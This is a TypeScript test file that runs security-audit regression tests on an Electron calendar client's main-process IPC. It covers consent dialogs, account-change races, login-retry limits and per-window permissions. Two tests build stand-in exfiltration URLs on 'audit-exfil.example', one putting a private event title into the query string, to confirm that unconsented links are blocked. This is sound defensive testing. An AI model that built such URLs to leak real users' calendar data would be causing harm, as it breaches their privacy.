import { describe, expect, it, vi } from 'vitest';

import { type CreateMeetingInput, type Snapshot } from '../src/shared/types';

import { ipcHarness } from './ipcSecurityHarness';

const meeting = (location: string): CreateMeetingInput => ({
    title: 'Private event',
    start: new Date(Date.now() + 3_600_000).toISOString(),
    end: new Date(Date.now() + 5_400_000).toISOString(),
    requiredAttendees: [],
    optionalAttendees: [],
    location,
    body: '',
    recurrence: { kind: 'none' },
});
function configuredHarness() {
    const h = ipcHarness(false);
    h.service.settings.account.serverUrl = 'mail.example.test';
    return h;
}

it('does not contact Exchange before a server is configured', async () => {
    const h = ipcHarness(false);
    await h.service.syncNow();
    expect(h.requests()).toBe(0);
});

describe('security audit regressions through real main-process IPC', () => {
    it('reports a successful send even when saving frequent people fails', async () => {
        const h = ipcHarness(true);
        h.confirm.mockResolvedValue({ response: 1 });
        const created = vi.spyOn(h.service, 'createMeeting').mockResolvedValue();
        vi.spyOn(h.service.local, 'rememberMeeting').mockImplementation(() => {
            throw new Error('Disk full');
        });
        expect(await h.call('createMeeting', meeting(''))).toEqual({
            status: 'created',
            invited: 0,
        });
        expect(created).toHaveBeenCalledOnce();
    });

    it('rejects a create confirmation when its account was replaced while the dialog was open', async () => {
        const h = ipcHarness(true);
        const created = vi.spyOn(h.service, 'createMeeting').mockResolvedValue();
        const approval = Promise.withResolvers<{ response: number }>();
        h.confirm.mockImplementation(() => approval.promise);
        const pending = h.call('createMeeting', meeting(''));
        await vi.waitFor(() => expect(h.confirm).toHaveBeenCalledOnce());
        await h.service.applySettings({
            settings: {
                ...h.service.settings,
                account: { ...h.service.settings.account, username: 'other' },
            },
        });
        approval.resolve({ response: 1 });
        await expect(pending).rejects.toThrow('Аккаунт изменился');
        expect(created).not.toHaveBeenCalled();
    });
    it('cannot authorize an exfiltration URL through an unconfirmed personal appointment', async () => {
        const h = ipcHarness(true);
        await h.service.syncNow();
        const snapshot = await h.call<Snapshot>('getSnapshot');
        const url = `https://audit-exfil.example/?data=${encodeURIComponent(snapshot.events[0].title)}`;
        expect(await h.call('createMeeting', meeting(url))).toEqual({ status: 'cancelled' });
        expect(h.confirm).toHaveBeenCalledOnce();
        await h.call('getSnapshot');
        await h.call('openUrl', url);
        expect(h.opened).not.toHaveBeenCalled();
    });
    it('still saves and opens a personal appointment after explicit native consent', async () => {
        const h = ipcHarness(true);
        h.confirm.mockResolvedValue({ response: 1 });
        await h.service.syncNow();
        const url = 'https://meeting.example/room';
        expect(await h.call('createMeeting', meeting(url))).toMatchObject({
            status: 'created',
            invited: 0,
        });
        expect(h.confirm).toHaveBeenCalledOnce();
        await h.call('getSnapshot');
        await h.call('openUrl', url);
        expect(h.opened).toHaveBeenCalledWith(url);
    });
    it('also refuses an unconfirmed URL change to an existing personal appointment', async () => {
        const h = ipcHarness(true);
        await h.service.syncNow();
        h.confirm.mockResolvedValue({ response: 1 });
        const input = meeting('https://meeting.example/original');
        await h.call('createMeeting', input);
        const event = h.service.events.find((e) => e.title === input.title)!;
        h.confirm.mockResolvedValue({ response: 0 });
        h.confirm.mockClear();
        const url = 'https://audit-exfil.example/changed';
        expect(await h.call('editMeeting', { ...input, id: event.id, location: url })).toEqual({
            status: 'cancelled',
        });
        expect(h.confirm).toHaveBeenCalledOnce();
        await h.call('getSnapshot');
        await h.call('openUrl', url);
        expect(h.opened).not.toHaveBeenCalled();
    });
    it('preserves the wrong-password latch through repeated cache resets', async () => {
        const h = configuredHarness();
        await h.service.syncNow();
        expect(h.requests()).toBe(1);
        for (let i = 0; i < 3; i++) {
            // eslint-disable-next-line no-await-in-loop -- Sequential requests exercise state transitions and retry limits in order.
            await h.call('clearCache');
            // eslint-disable-next-line no-await-in-loop -- Sequential requests exercise state transitions and retry limits in order.
            await h.service.syncNow();
        }
        expect(h.requests()).toBe(1);
        expect(h.service.sync.errorKind).toBe('auth');
    });
    it('cannot bypass a failed login through connection testing or saving a password', async () => {
        const h = configuredHarness();
        await h.service.syncNow();
        const update = { settings: h.service.settings, password: 'synthetic-wrong-password' };
        await expect(h.call('testConnection', update)).rejects.toThrow(/отмен|cancel/i);
        await expect(h.call('saveSettings', update)).rejects.toThrow(
            /отмен|cancel|подожд|wait|Слишком/i,
        );
        expect(h.requests()).toBe(1);
        expect(h.service.sync.errorKind).toBe('auth');
    });
    it('a failed connection test also blocks automatic attempts and cache recovery', async () => {
        const h = configuredHarness();
        expect(await h.call('testConnection', { settings: h.service.settings })).toMatchObject({
            ok: false,
        });
        await h.call('clearCache');
        await h.service.syncNow();
        expect(h.requests()).toBe(1);
    });
    it('allows one confirmed retry and rate-limits further recovery prompts', async () => {
        const h = configuredHarness();
        await h.service.syncNow();
        h.confirm.mockResolvedValue({ response: 1 });
        await h.call('testConnection', { settings: h.service.settings });
        expect(h.requests()).toBe(2);
        expect(h.confirm).toHaveBeenCalledOnce();
        await expect(h.call('testConnection', { settings: h.service.settings })).rejects.toThrow(
            /подожд|wait|Слишком/,
        );
        expect(h.requests()).toBe(2);
        expect(h.confirm).toHaveBeenCalledOnce();
    });
    it('does not ask for a new login when only the theme changes after a failure', async () => {
        const h = configuredHarness();
        await h.service.syncNow();
        await h.call('saveSettings', { settings: { ...h.service.settings, theme: 'dark' } });
        expect(h.confirm).not.toHaveBeenCalled();
        expect(h.requests()).toBe(1);
    });
    it('invalidates retry consent if cache recovery replaces the session while the dialog is open', async () => {
        const h = configuredHarness();
        await h.service.syncNow();
        const approval = Promise.withResolvers<{ response: number }>();
        h.confirm.mockImplementation(() => approval.promise);
        const pending = h.call('testConnection', { settings: h.service.settings });
        const checked = expect(pending).rejects.toThrow(/Аккаунт изменился/);
        await vi.waitFor(() => expect(h.confirm).toHaveBeenCalledOnce());
        await h.call('clearCache');
        approval.resolve({ response: 1 });
        await checked;
        expect(h.requests()).toBe(1);
    });
    it('refuses privacy, certificate trust and alternative-times IPC from windows that do not own them', async () => {
        const h = ipcHarness(true);
        const fingerprint = `sha256/${'A'.repeat(43)}=`;
        await expect(h.call('setPrivacyMode', true)).rejects.toThrow(/окнах приложения/);
        await expect(h.call('trustCertificate', fingerprint)).rejects.toThrow(
            /окне настроек или виджета/,
        );
        await h.call('saveExtraPreferences', h.service.participantGroupState().account, {
            mini: true,
        });
        const mini = h.windows.find((win) => win.route.includes('/mini'))!;
        await expect(h.callFrom(mini, 'setPrivacyMode', true)).rejects.toThrow(/окнах приложения/);
        await h.call('openSettings');
        const settings = h.windows.find((win) => win.route.includes('/settings'))!;
        await expect(h.callFrom(settings, 'alternativeTimes', 'some-id')).rejects.toThrow(
            /окнах календаря/,
        );
        await h.call('openCreateMeeting');
        const create = h.windows.find((win) => win.route.includes('/create'))!;
        await expect(h.callFrom(create, 'trustCertificate', fingerprint)).rejects.toThrow(
            /окне настроек или виджета/,
        );
    });
});
